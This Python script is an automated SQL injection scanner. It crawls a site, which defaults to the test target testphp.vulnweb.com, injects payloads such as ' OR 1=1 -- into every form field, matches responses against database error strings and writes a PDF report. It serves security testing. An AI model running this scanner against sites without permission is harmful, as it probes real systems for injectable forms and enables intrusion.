import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse
from collections import deque
from fpdf import FPDF

# ---------- GLOBAL SETTINGS ----------
MAX_PAGES = 30
PAYLOADS = ["'", '"', "' OR 1=1 --", '" OR "1"="1']

s = requests.Session()
s.headers["User-Agent"] = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Safari/537.36"
)

# ---------- FORM HANDLING ----------
def get_forms(url):
    try:
        resp = s.get(url, timeout=10)
        soup = BeautifulSoup(resp.content, "html.parser")
        return soup.find_all("form")
    except Exception as e:
        print(f"[!] Error getting forms from {url}: {e}")
        return []

def form_details(form):
    details = {}
    action = form.attrs.get("action")
    method = form.attrs.get("method", "get")
    inputs = []
    for input_tag in form.find_all("input"):
        input_type = input_tag.attrs.get("type", "text")
        input_name = input_tag.attrs.get("name")
        input_value = input_tag.attrs.get("value", "")
        if input_name:
            inputs.append({"type": input_type, "name": input_name, "value": input_value})
    for textarea in form.find_all("textarea"):
        ta_name = textarea.attrs.get("name")
        if ta_name:
            ta_value = textarea.text if textarea.text else ""
            inputs.append({"type": "textarea", "name": ta_name, "value": ta_value})
    for select in form.find_all("select"):
        sel_name = select.attrs.get("name")
        if sel_name:
            selected_option = select.find("option", selected=True)
            sel_value = selected_option.attrs.get("value") if selected_option else ""
            inputs.append({"type": "select", "name": sel_name, "value": sel_value})
    details["action"] = action
    details["method"] = method
    details["inputs"] = inputs
    return details

def vulnerable(response):
    errors = {
        # General DB errors:
        "you have an error in your sql syntax",
        "warning: mysql",
        "unclosed quotation mark after the character string",
        "quoted string not properly terminated",
        "pg_query()",
        "pg_exec()",
        "fatal error",
        "ora-01756",
        "microsoft oledb provider for sql server",
        "microsoft ole db provider for odbc drivers",
        "incorrect syntax near",
        "sqlite error",
        "unrecognized token",
    }
    low_resp = response.content.decode(errors="ignore").lower()
    for err in errors:
        if err in low_resp:
            return err
    return None

# ---------- SPIDER: CRAWL THE WHOLE SITE ----------
def find_links(url, html):
    soup = BeautifulSoup(html, "html.parser")
    domain = urlparse(url).netloc
    links = set()
    for a_tag in soup.find_all("a", href=True):
        href = urljoin(url, a_tag['href'])
        parsed = urlparse(href)
        if parsed.netloc == domain and href.startswith("http"):
            links.add(href.split("#")[0])
    return links

def crawl_website(start_url, max_pages=30):
    visited = set()
    to_visit = deque([start_url])
    scan_results = []
    print(f"[Crawler] Starting at {start_url}")

    while to_visit and len(visited) < max_pages:
        url = to_visit.popleft()
        if url in visited:
            continue
        try:
            resp = s.get(url, timeout=10)
            html = resp.text
        except Exception as e:
            print(f"[Crawler] Error fetching {url}: {e}")
            continue
        visited.add(url)
        print(f"[Crawler] ({len(visited)}) Scanning: {url}")

        # --- Scan forms in this page ---
        forms = get_forms(url)
        for form in forms:
            details = form_details(form)
            target_url = urljoin(url, details["action"]) if details["action"] else url
            for payload in PAYLOADS:
                data = {}
                used_fields = []
                for input_tag in details["inputs"]:
                    if input_tag["type"] in ["hidden", "textarea", "select"] or input_tag.get("value"):
                        data[input_tag["name"]] = (input_tag.get("value", "") or "") + payload
                    elif input_tag["type"] != "submit":
                        data[input_tag["name"]] = f"test{payload}"
                    used_fields.append(input_tag["name"])
                try:
                    if details["method"].lower() == "post":
                        res = s.post(target_url, data=data, timeout=10)
                    else:
                        res = s.get(target_url, params=data, timeout=10)
                except Exception as e:
                    print(f"[Scanner] {target_url} - request error: {e}")
                    continue
                vuln = vulnerable(res)
                scan_results.append({
                    "url": url,
                    "target_url": target_url,
                    "form_action": details["action"],
                    "form_method": details["method"],
                    "form_fields": ','.join(used_fields),
                    "payload": payload,
                    "vulnerable": bool(vuln),
                    "error_found": vuln or "",
                    "response_snippet": res.text[:100]
                })
        # --- Discover and queue internal links ---
        for link in find_links(url, html):
            if link not in visited and link not in to_visit:
                to_visit.append(link)
    return scan_results

# ---------- PDF REPORTING ----------
def write_pdf_report(results, filename="scan_report.pdf"):
    pdf = FPDF(orientation="L", unit="mm", format="A4")  # LANDSCAPE
    pdf.add_page()
    pdf.set_auto_page_break(auto=True, margin=15)
    pdf.set_font("Arial", "B", 12)
    pdf.cell(277, 10, txt="Website Vulnerability Scan Report", ln=True, align='C')
    pdf.set_font("Arial", "", 10)
    pdf.ln(10)

    headers = ["Page URL", "Form Target", "Method", "Fields", "Payload", "Vulnerable", "Error Type"]
    # Increased widths to fill the landscape page comfortably
    col_widths = [60, 75, 15, 35, 20, 18, 60]

    # Table header
    for i, header in enumerate(headers):
        pdf.cell(col_widths[i], 8, header, 1, 0, "C")
    pdf.ln()

    for entry in results:
        row = [
            str(entry.get("url", ""))[:55],
            str(entry.get("target_url", ""))[:45],
            str(entry.get("form_method", "")),
            str(entry.get("form_fields", ""))[:30],
            str(entry.get("payload", "")),
            "YES" if entry.get("vulnerable") else "NO",
            str(entry.get("error_found", ""))[:65]
        ]
        for i, item in enumerate(row):
            pdf.cell(col_widths[i], 8, item, 1)
        pdf.ln()

    pdf.output(filename)
    print(f"[Report] PDF report saved to {filename}")


# ---------- MAIN ----------
if __name__ == "__main__":
    start_url = "http://testphp.vulnweb.com"  # Change to your test website
    results = crawl_website(start_url, max_pages=MAX_PAGES)
    write_pdf_report(results)
